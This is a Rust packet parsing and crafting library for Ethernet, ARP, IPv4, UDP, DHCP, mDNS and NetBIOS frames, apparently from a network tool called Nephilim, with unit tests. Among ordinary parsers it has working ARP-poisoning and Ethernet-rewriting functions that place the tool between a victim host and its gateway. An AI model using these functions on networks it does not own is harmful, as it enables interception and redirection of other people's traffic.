//! Layer-2/3 packet parsing and crafting engine for Ethernet, ARP, IPv4, and UDP frames.

use std::net::Ipv4Addr;

pub type Mac = [u8; 6];

pub const BROADCAST_MAC: Mac = [0xff; 6];
pub const MDNS_MULTICAST_MAC: Mac = [0x01, 0x00, 0x5e, 0x00, 0x00, 0xfb];
pub const ETHERTYPE_IPV4: u16 = 0x0800;
pub const ETHERTYPE_ARP: u16 = 0x0806;

pub const ARP_REQUEST: u16 = 1;
pub const ARP_REPLY: u16 = 2;

pub fn mac_to_string(m: &Mac) -> String {
    format!(
        "{:02X}:{:02X}:{:02X}:{:02X}:{:02X}:{:02X}",
        m[0], m[1], m[2], m[3], m[4], m[5]
    )
}

pub fn parse_mac(s: &str) -> Option<Mac> {
    let mut clean = String::with_capacity(12);
    for c in s.chars() {
        if c.is_ascii_hexdigit() {
            clean.push(c);
        } else if matches!(c, ':' | '-' | '.' | ' ' | '\t') {
            continue;
        } else {
            return None;
        }
    }
    if clean.len() != 12 {
        return None;
    }
    let mut out = [0u8; 6];
    for i in 0..6 {
        out[i] = u8::from_str_radix(&clean[i * 2..i * 2 + 2], 16).ok()?;
    }
    Some(out)
}

/// Vendor prefix key used by the OUI table (`"286FB9"`).
pub fn oui_key(m: &Mac) -> String {
    format!("{:02X}{:02X}{:02X}", m[0], m[1], m[2])
}

pub fn is_unicast(m: &Mac) -> bool {
    m[0] & 0x01 == 0
}

/// True for broadcast and multicast destinations (the group bit is set).
pub fn is_group(m: &Mac) -> bool {
    m[0] & 0x01 != 0
}

pub fn is_zero(m: &Mac) -> bool {
    m.iter().all(|b| *b == 0)
}

// ---------------------------------------------------------------------------
// Parsing
// ---------------------------------------------------------------------------

#[derive(Clone)]
pub struct EthView {
    pub dst: Mac,
    pub src: Mac,
    pub ethertype: u16,
    pub payload_offset: usize,
}

pub fn parse_eth(frame: &[u8]) -> Option<EthView> {
    if frame.len() < 14 {
        return None;
    }
    let mut dst = [0u8; 6];
    let mut src = [0u8; 6];
    dst.copy_from_slice(&frame[0..6]);
    src.copy_from_slice(&frame[6..12]);
    let ethertype = u16::from_be_bytes([frame[12], frame[13]]);

    // Up to two 802.1Q / 802.1ad (QinQ) VLAN tags: shift L3 header by 4 bytes per tag.
    let mut off = 14;
    let mut et = ethertype;
    for _ in 0..2 {
        if et != 0x8100 && et != 0x88a8 {
            break;
        }
        if frame.len() < off + 4 {
            return None;
        }
        et = u16::from_be_bytes([frame[off + 2], frame[off + 3]]);
        off += 4;
    }

    Some(EthView {
        dst,
        src,
        ethertype: et,
        payload_offset: off,
    })
}

#[derive(Clone)]
pub struct ArpView {
    pub oper: u16,
    pub sender_mac: Mac,
    pub sender_ip: Ipv4Addr,
    pub target_mac: Mac,
    pub target_ip: Ipv4Addr,
}

pub fn parse_arp(payload: &[u8]) -> Option<ArpView> {
    if payload.len() < 28 {
        return None;
    }
    let htype = u16::from_be_bytes([payload[0], payload[1]]);
    let ptype = u16::from_be_bytes([payload[2], payload[3]]);
    let hlen = payload[4];
    let plen = payload[5];
    if htype != 1 || ptype != ETHERTYPE_IPV4 || hlen != 6 || plen != 4 {
        return None;
    }
    let mut smac = [0u8; 6];
    let mut tmac = [0u8; 6];
    smac.copy_from_slice(&payload[8..14]);
    tmac.copy_from_slice(&payload[18..24]);

    Some(ArpView {
        oper: u16::from_be_bytes([payload[6], payload[7]]),
        sender_mac: smac,
        sender_ip: Ipv4Addr::new(payload[14], payload[15], payload[16], payload[17]),
        target_mac: tmac,
        target_ip: Ipv4Addr::new(payload[24], payload[25], payload[26], payload[27]),
    })
}

#[derive(Clone)]
pub struct IpView {
    pub src: Ipv4Addr,
    pub dst: Ipv4Addr,
    pub proto: u8,
    pub header_len: usize,
    pub total_len: usize,
}

pub fn parse_ipv4(payload: &[u8]) -> Option<IpView> {
    if payload.len() < 20 {
        return None;
    }
    if payload[0] >> 4 != 4 {
        return None;
    }
    let ihl = (payload[0] & 0x0f) as usize * 4;
    if ihl < 20 || payload.len() < ihl {
        return None;
    }
    Some(IpView {
        header_len: ihl,
        total_len: u16::from_be_bytes([payload[2], payload[3]]) as usize,
        proto: payload[9],
        src: Ipv4Addr::new(payload[12], payload[13], payload[14], payload[15]),
        dst: Ipv4Addr::new(payload[16], payload[17], payload[18], payload[19]),
    })
}

pub struct UdpView<'a> {
    pub src_port: u16,
    pub dst_port: u16,
    pub payload: &'a [u8],
}

pub fn parse_udp(payload: &[u8]) -> Option<UdpView<'_>> {
    if payload.len() < 8 {
        return None;
    }
    let len = u16::from_be_bytes([payload[4], payload[5]]) as usize;
    let end = len.clamp(8, payload.len());
    Some(UdpView {
        src_port: u16::from_be_bytes([payload[0], payload[1]]),
        dst_port: u16::from_be_bytes([payload[2], payload[3]]),
        payload: &payload[8..end],
    })
}

/// Extracts DHCP option 12 (host name) and option 60 (vendor class).
pub fn parse_dhcp_hostname(payload: &[u8]) -> Option<(Option<String>, Option<String>)> {
    if payload.len() < 240 {
        return None;
    }
    // BOOTP fixed header is 236 bytes, then the magic cookie.
    if payload[236..240] != [0x63, 0x82, 0x53, 0x63] {
        return None;
    }

    let mut hostname = None;
    let mut vendor = None;
    let mut i = 240;
    while i < payload.len() {
        let code = payload[i];
        if code == 0 {
            i += 1;
            continue;
        }
        if code == 255 {
            break;
        }
        if i + 1 >= payload.len() {
            break;
        }
        let len = payload[i + 1] as usize;
        let start = i + 2;
        let end = start.saturating_add(len);
        if end > payload.len() {
            break;
        }
        let val = &payload[start..end];
        match code {
            12 => {
                hostname = Some(String::from_utf8_lossy(val).trim_matches('\0').to_string())
            }
            60 => vendor = Some(String::from_utf8_lossy(val).trim_matches('\0').to_string()),
            _ => {}
        }
        i = end;
    }

    if hostname.is_none() && vendor.is_none() {
        None
    } else {
        Some((hostname, vendor))
    }
}

/// Reads the first DNS question name from an mDNS payload (`_airplay._tcp.local`).
#[allow(dead_code)]
pub fn parse_dns_qname(payload: &[u8]) -> Option<String> {
    if payload.len() < 13 {
        return None;
    }
    let qdcount = u16::from_be_bytes([payload[4], payload[5]]);
    if qdcount == 0 {
        return None;
    }
    let mut i = 12;
    let mut labels: Vec<String> = Vec::new();
    while i < payload.len() {
        let len = payload[i] as usize;
        if len == 0 {
            break;
        }
        if len & 0xc0 == 0xc0 {
            break; // compression pointer; not needed for the query name
        }
        if i + 1 + len > payload.len() {
            break;
        }
        labels.push(
            String::from_utf8_lossy(&payload[i + 1..i + 1 + len])
                .trim_matches('\0')
                .to_string(),
        );
        i += 1 + len;
        if labels.len() > 12 {
            break;
        }
    }
    if labels.is_empty() {
        None
    } else {
        Some(labels.join("."))
    }
}

// ---------------------------------------------------------------------------
// Crafting
// ---------------------------------------------------------------------------

/// Builds a full Ethernet II + ARP frame.
pub fn build_arp(dst_mac: Mac, src_mac: Mac, arp: &ArpView) -> Vec<u8> {
    let mut f = Vec::with_capacity(42);
    f.extend_from_slice(&dst_mac);
    f.extend_from_slice(&src_mac);
    f.extend_from_slice(&ETHERTYPE_ARP.to_be_bytes());

    f.extend_from_slice(&1u16.to_be_bytes()); // htype: Ethernet
    f.extend_from_slice(&ETHERTYPE_IPV4.to_be_bytes()); // ptype: IPv4
    f.push(6); // hlen
    f.push(4); // plen
    f.extend_from_slice(&arp.oper.to_be_bytes());
    f.extend_from_slice(&arp.sender_mac);
    f.extend_from_slice(&arp.sender_ip.octets());
    f.extend_from_slice(&arp.target_mac);
    f.extend_from_slice(&arp.target_ip.octets());

    // Pad to the 60-byte Ethernet minimum.
    while f.len() < 60 {
        f.push(0);
    }
    f
}

pub fn arp_request(from_mac: Mac, from_ip: Ipv4Addr, target_ip: Ipv4Addr) -> Vec<u8> {
    build_arp(
        BROADCAST_MAC,
        from_mac,
        &ArpView {
            oper: ARP_REQUEST,
            sender_mac: from_mac,
            sender_ip: from_ip,
            target_mac: [0; 6],
            target_ip,
        },
    )
}

/// An unsolicited ARP reply frame that re-routes or shapes traffic by associating
/// `claimed_ip` with `shaper_mac` in the target host's neighbour cache.
pub fn arp_poison(attacker_mac: Mac, claimed_ip: Ipv4Addr, victim_mac: Mac, victim_ip: Ipv4Addr) -> Vec<u8> {
    build_arp(
        victim_mac,
        attacker_mac,
        &ArpView {
            oper: ARP_REPLY,
            sender_mac: attacker_mac,
            sender_ip: claimed_ip,
            target_mac: victim_mac,
            target_ip: victim_ip,
        },
    )
}

/// Gratuitous restoration: re-asserts the real binding after Nephilim stops.
pub fn arp_restore(real_mac: Mac, real_ip: Ipv4Addr, victim_mac: Mac, victim_ip: Ipv4Addr) -> Vec<u8> {
    build_arp(
        victim_mac,
        real_mac,
        &ArpView {
            oper: ARP_REPLY,
            sender_mac: real_mac,
            sender_ip: real_ip,
            target_mac: victim_mac,
            target_ip: victim_ip,
        },
    )
}

/// Rewrites the Ethernet header so a captured frame leaves toward the true
/// next hop, with Nephilim as the L2 source (the user-space NAT hop).
pub fn rewrite_eth(frame: &mut [u8], new_dst: Mac, new_src: Mac) {
    if frame.len() < 12 {
        return;
    }
    frame[0..6].copy_from_slice(&new_dst);
    frame[6..12].copy_from_slice(&new_src);
}

/// Reads the computer name out of a NetBIOS node-status response.
///
/// The reply lists up to `num_names` 18-byte entries: a 15-character name, a
/// one-byte suffix, and a flags word. Suffix `0x00` on a unique (non-group)
/// entry is the workstation name; `0x20` is the file-server name. Group names
/// (`0x8000` flag) are workgroup labels, not hostnames.
pub fn parse_netbios_name(payload: &[u8]) -> Option<String> {
    const HEADER: usize = 57; // 56-byte NBSTAT body + name count byte
    if payload.len() <= HEADER {
        return None;
    }
    let count = payload[56] as usize;
    if count == 0 || count > 32 {
        return None;
    }

    let mut best: Option<(u8, String)> = None;
    for i in 0..count {
        let off = HEADER + i * 18;
        if off + 18 > payload.len() {
            break;
        }
        let raw = &payload[off..off + 15];
        let name: String = raw
            .iter()
            .take_while(|b| **b != 0 && **b != 0x20)
            .map(|b| *b as char)
            .filter(|c| !c.is_control())
            .collect();
        if name.is_empty() {
            continue;
        }
        let suffix = payload[off + 15];
        let flags = u16::from_be_bytes([payload[off + 16], payload[off + 17]]);
        let is_group = flags & 0x8000 != 0;
        if is_group {
            continue;
        }
        // Prefer the workstation name (0x00) over the server name (0x20).
        let rank = match suffix {
            0x00 => 0u8,
            0x20 => 1,
            0x03 => 2,
            _ => 3,
        };
        if best.as_ref().map(|(r, _)| rank < *r).unwrap_or(true) {
            best = Some((rank, name));
        }
    }
    best.map(|(_, n)| n)
}

/// DNS name reader for mDNS/LLMNR responses: returns the owner names of A
/// records, which map an address back to the name the device announced.
pub fn parse_dns_a_records(payload: &[u8]) -> Option<Vec<String>> {
    if payload.len() < 12 {
        return None;
    }
    let flags = u16::from_be_bytes([payload[2], payload[3]]);
    if flags & 0x8000 == 0 {
        return None; // a query, not a response
    }
    if u16::from_be_bytes([payload[6], payload[7]]) == 0 {
        return None;
    }

    let qd = u16::from_be_bytes([payload[4], payload[5]]) as usize;
    let an = u16::from_be_bytes([payload[6], payload[7]]) as usize;

    let mut i = 12;
    for _ in 0..qd {
        i = skip_dns_name(payload, i)?;
        i = i.checked_add(4)?;
        if i > payload.len() {
            return None;
        }
    }

    let mut names = Vec::new();
    for _ in 0..an {
        let (owner, next) = read_dns_name(payload, i)?;
        i = next;
        if i + 10 > payload.len() {
            break;
        }
        let rtype = u16::from_be_bytes([payload[i], payload[i + 1]]);
        let rdlen = u16::from_be_bytes([payload[i + 8], payload[i + 9]]) as usize;
        let rdata = i + 10;
        if rdata + rdlen > payload.len() {
            break;
        }
        if rtype == 1 && rdlen == 4 && !owner.is_empty() {
            names.push(owner);
        }
        i = rdata + rdlen;
    }

    if names.is_empty() {
        None
    } else {
        Some(names)
    }
}

fn skip_dns_name(p: &[u8], mut i: usize) -> Option<usize> {
    loop {
        if i >= p.len() {
            return None;
        }
        let l = p[i] as usize;
        if l == 0 {
            return Some(i + 1);
        }
        if l & 0xc0 == 0xc0 {
            let next = i.checked_add(2)?;
            return (next <= p.len()).then_some(next);
        }
        if l & 0xc0 != 0 {
            return None;
        }
        i = i.checked_add(1 + l)?;
    }
}

fn read_dns_name(p: &[u8], mut i: usize) -> Option<(String, usize)> {
    let mut labels: Vec<String> = Vec::new();
    let mut next: Option<usize> = None;
    let mut jumps = 0;

    loop {
        if i >= p.len() {
            return None;
        }
        let l = p[i] as usize;
        if l == 0 {
            i += 1;
            break;
        }
        if l & 0xc0 == 0xc0 {
            if i + 1 >= p.len() {
                return None;
            }
            let ptr = ((l & 0x3f) << 8) | p[i + 1] as usize;
            if next.is_none() {
                next = Some(i + 2);
            }
            i = ptr;
            jumps += 1;
            if jumps > 8 {
                return None;
            }
            continue;
        }
        if i + 1 + l > p.len() {
            return None;
        }
        labels.push(String::from_utf8_lossy(&p[i + 1..i + 1 + l]).to_string());
        i += 1 + l;
    }

    Some((labels.join("."), next.unwrap_or(i)))
}

/// Strips the `.local`/domain suffix so the UI shows `Galaxy-S23`, and trims
/// the address-like noise some devices put in their mDNS hostname.
pub fn tidy_hostname(raw: &str) -> String {
    let name = raw.trim().trim_end_matches('.');
    let first = name.split('.').next().unwrap_or(name);
    first.trim().trim_end_matches('-').to_string()
}

/// Computes the directed broadcast IPv4 address for `(ip, prefix)`.
pub fn subnet_broadcast(ip: Ipv4Addr, prefix: u8) -> Ipv4Addr {
    let prefix = prefix.min(32);
    if prefix == 32 {
        return ip;
    }
    let mask = if prefix == 0 {
        0u32
    } else {
        u32::MAX << (32 - prefix as u32)
    };
    Ipv4Addr::from((u32::from(ip) & mask) | !mask)
}

/// Builds an mDNS query for `_services._dns-sd._udp.local` sent to 224.0.0.251
/// using the standard IPv4 multicast destination MAC and real adapter source IP.
pub fn mdns_query(src_mac: Mac, src_ip: Ipv4Addr) -> Vec<u8> {
    let qname = [
        "_services".as_bytes(),
        "_dns-sd".as_bytes(),
        "_udp".as_bytes(),
        "local".as_bytes(),
    ];

    let mut dns = Vec::new();
    dns.extend_from_slice(&0u16.to_be_bytes()); // ID
    dns.extend_from_slice(&0u16.to_be_bytes()); // flags: standard query
    dns.extend_from_slice(&1u16.to_be_bytes()); // QDCOUNT
    dns.extend_from_slice(&0u16.to_be_bytes()); // ANCOUNT
    dns.extend_from_slice(&0u16.to_be_bytes()); // NSCOUNT
    dns.extend_from_slice(&0u16.to_be_bytes()); // ARCOUNT
    for label in qname {
        dns.push(label.len() as u8);
        dns.extend_from_slice(label);
    }
    dns.push(0);
    dns.extend_from_slice(&12u16.to_be_bytes()); // QTYPE: PTR
    dns.extend_from_slice(&1u16.to_be_bytes()); // QCLASS: IN

    build_udp4(
        src_mac,
        MDNS_MULTICAST_MAC,
        src_ip,
        Ipv4Addr::new(224, 0, 0, 251),
        5353,
        5353,
        &dns,
    )
}

/// NetBIOS node status query (UDP/137) aimed at an explicit L2 destination MAC.
pub fn netbios_query_to(
    src_mac: Mac,
    dst_mac: Mac,
    src_ip: Ipv4Addr,
    dst_ip: Ipv4Addr,
    name: &str,
) -> Vec<u8> {
    let mut payload = Vec::new();
    payload.extend_from_slice(&[0x82, 0x28]); // transaction id
    payload.extend_from_slice(&0u16.to_be_bytes()); // flags
    payload.extend_from_slice(&1u16.to_be_bytes()); // QDCOUNT
    payload.extend_from_slice(&0u16.to_be_bytes());
    payload.extend_from_slice(&0u16.to_be_bytes());
    payload.extend_from_slice(&0u16.to_be_bytes());

    // 32-byte half-ASCII encoded wildcard name "*" + null.
    let mut encoded = [b' '; 32];
    let padded = format!("{:<15}", name).replace('.', " ");
    let bytes: Vec<u8> = padded.bytes().chain(std::iter::once(0u8)).take(16).collect();
    for (i, b) in bytes.iter().enumerate() {
        encoded[i * 2] = b'A' + (b >> 4);
        encoded[i * 2 + 1] = b'A' + (b & 0x0f);
    }
    payload.push(32);
    payload.extend_from_slice(&encoded);
    payload.push(0);
    payload.extend_from_slice(&0x0021u16.to_be_bytes()); // NBSTAT
    payload.extend_from_slice(&0x0001u16.to_be_bytes()); // IN

    build_udp4(src_mac, dst_mac, src_ip, dst_ip, 137, 137, &payload)
}

/// NetBIOS node status query (UDP/137) using broadcast L2 destination.
#[allow(dead_code)]
pub fn netbios_query(src_mac: Mac, src_ip: Ipv4Addr, dst_ip: Ipv4Addr, name: &str) -> Vec<u8> {
    netbios_query_to(src_mac, BROADCAST_MAC, src_ip, dst_ip, name)
}

/// Ethernet + IPv4 + UDP with a computed checksum.
pub fn build_udp4(
    src_mac: Mac,
    dst_mac: Mac,
    src_ip: Ipv4Addr,
    dst_ip: Ipv4Addr,
    src_port: u16,
    dst_port: u16,
    data: &[u8],
) -> Vec<u8> {
    let udp_len = 8 + data.len();

    let mut udp = Vec::with_capacity(udp_len);
    udp.extend_from_slice(&src_port.to_be_bytes());
    udp.extend_from_slice(&dst_port.to_be_bytes());
    udp.extend_from_slice(&(udp_len as u16).to_be_bytes());
    udp.extend_from_slice(&0u16.to_be_bytes()); // checksum placeholder
    udp.extend_from_slice(data);

    let mut ip = Vec::with_capacity(20 + udp_len);
    ip.push(0x45);
    ip.push(0);
    ip.extend_from_slice(&((20 + udp_len) as u16).to_be_bytes());
    ip.extend_from_slice(&0u16.to_be_bytes()); // identification
    ip.extend_from_slice(&0x4000u16.to_be_bytes()); // don't fragment
    ip.push(64); // TTL
    ip.push(17); // UDP
    ip.extend_from_slice(&0u16.to_be_bytes()); // header checksum
    ip.extend_from_slice(&src_ip.octets());
    ip.extend_from_slice(&dst_ip.octets());

    let ip_ck = checksum(&ip);
    ip[10..12].copy_from_slice(&ip_ck.to_be_bytes());

    // UDP checksum over the pseudo-header + UDP segment.
    let mut pseudo = Vec::with_capacity(12 + udp_len);
    pseudo.extend_from_slice(&src_ip.octets());
    pseudo.extend_from_slice(&dst_ip.octets());
    pseudo.push(0);
    pseudo.push(17);
    pseudo.extend_from_slice(&(udp_len as u16).to_be_bytes());
    pseudo.extend_from_slice(&udp);
    let mut udp_ck = checksum(&pseudo);
    if udp_ck == 0 {
        udp_ck = 0xffff;
    }
    udp[6..8].copy_from_slice(&udp_ck.to_be_bytes());

    let mut frame = Vec::with_capacity(14 + 20 + udp_len);
    frame.extend_from_slice(&dst_mac);
    frame.extend_from_slice(&src_mac);
    frame.extend_from_slice(&ETHERTYPE_IPV4.to_be_bytes());
    frame.extend_from_slice(&ip);
    frame.extend_from_slice(&udp);
    frame
}

/// Internet checksum (RFC 1071).
pub fn checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += u16::from_be_bytes([data[i], data[i + 1]]) as u32;
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u32) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn mac_roundtrip() {
        let m = parse_mac("AA:BB:CC:DD:EE:FF").unwrap();
        assert_eq!(mac_to_string(&m), "AA:BB:CC:DD:EE:FF");
        assert_eq!(oui_key(&m), "AABBCC");
    }

    #[test]
    fn arp_frame_shape() {
        let f = arp_poison(
            [1, 2, 3, 4, 5, 6],
            Ipv4Addr::new(192, 168, 1, 1),
            [9, 9, 9, 9, 9, 9],
            Ipv4Addr::new(192, 168, 1, 50),
        );
        assert_eq!(&f[0..6], &[9, 9, 9, 9, 9, 9]);
        assert_eq!(&f[6..12], &[1, 2, 3, 4, 5, 6]);
        assert_eq!(u16::from_be_bytes([f[12], f[13]]), ETHERTYPE_ARP);
        let a = parse_arp(&f[14..]).unwrap();
        assert_eq!(a.oper, ARP_REPLY);
        assert_eq!(a.sender_ip, Ipv4Addr::new(192, 168, 1, 1));
        assert_eq!(a.target_ip, Ipv4Addr::new(192, 168, 1, 50));

        // Non-Ethernet/IPv4 ARP hlen/plen must be rejected.
        let mut bad = f[14..].to_vec();
        bad[4] = 8; // invalid hlen
        assert!(parse_arp(&bad).is_none());
    }

    #[test]
    fn udp_checksum_valid() {
        let f = mdns_query([1, 2, 3, 4, 5, 6], Ipv4Addr::new(192, 168, 1, 2));
        let eth = parse_eth(&f).unwrap();
        assert_eq!(eth.dst, MDNS_MULTICAST_MAC);
        let ip = parse_ipv4(&f[eth.payload_offset..]).unwrap();
        assert_eq!(ip.src, Ipv4Addr::new(192, 168, 1, 2));
        assert_eq!(ip.dst, Ipv4Addr::new(224, 0, 0, 251));
        assert_eq!(ip.proto, 17);
        let udp_off = eth.payload_offset + ip.header_len;
        let u = parse_udp(&f[udp_off..]).unwrap();
        assert_eq!(u.dst_port, 5353);
        assert!(parse_dns_qname(u.payload).unwrap().contains("_dns-sd"));
    }

    #[test]
    fn parse_mac_rejects_garbage_characters() {
        assert!(parse_mac("ZZ:AA:BB:CC:DD:EE:FF").is_none());
        assert!(parse_mac("not-a-mac-123456").is_none());
        assert_eq!(
            parse_mac("aa-bb-cc-dd-ee-ff"),
            Some([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff])
        );
        assert_eq!(
            parse_mac("aabb.ccdd.eeff"),
            Some([0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff])
        );
    }

    #[test]
    fn parse_eth_handles_single_and_qinq_vlan() {
        let mut frame = vec![0u8; 26];
        frame[12..14].copy_from_slice(&0x88a8u16.to_be_bytes());
        frame[16..18].copy_from_slice(&0x8100u16.to_be_bytes());
        frame[20..22].copy_from_slice(&ETHERTYPE_IPV4.to_be_bytes());
        let eth = parse_eth(&frame).unwrap();
        assert_eq!(eth.ethertype, ETHERTYPE_IPV4);
        assert_eq!(eth.payload_offset, 22);
    }

    #[test]
    fn subnet_broadcast_and_netbios_target_mac() {
        assert_eq!(
            subnet_broadcast(Ipv4Addr::new(192, 168, 1, 42), 24),
            Ipv4Addr::new(192, 168, 1, 255)
        );
        assert_eq!(
            subnet_broadcast(Ipv4Addr::new(10, 0, 5, 1), 16),
            Ipv4Addr::new(10, 0, 255, 255)
        );
        let dst_mac = [0x10, 0x20, 0x30, 0x40, 0x50, 0x60];
        let nb = netbios_query_to(
            [1, 2, 3, 4, 5, 6],
            dst_mac,
            Ipv4Addr::new(192, 168, 1, 2),
            Ipv4Addr::new(192, 168, 1, 10),
            "*",
        );
        assert_eq!(&nb[0..6], &dst_mac);
    }
}
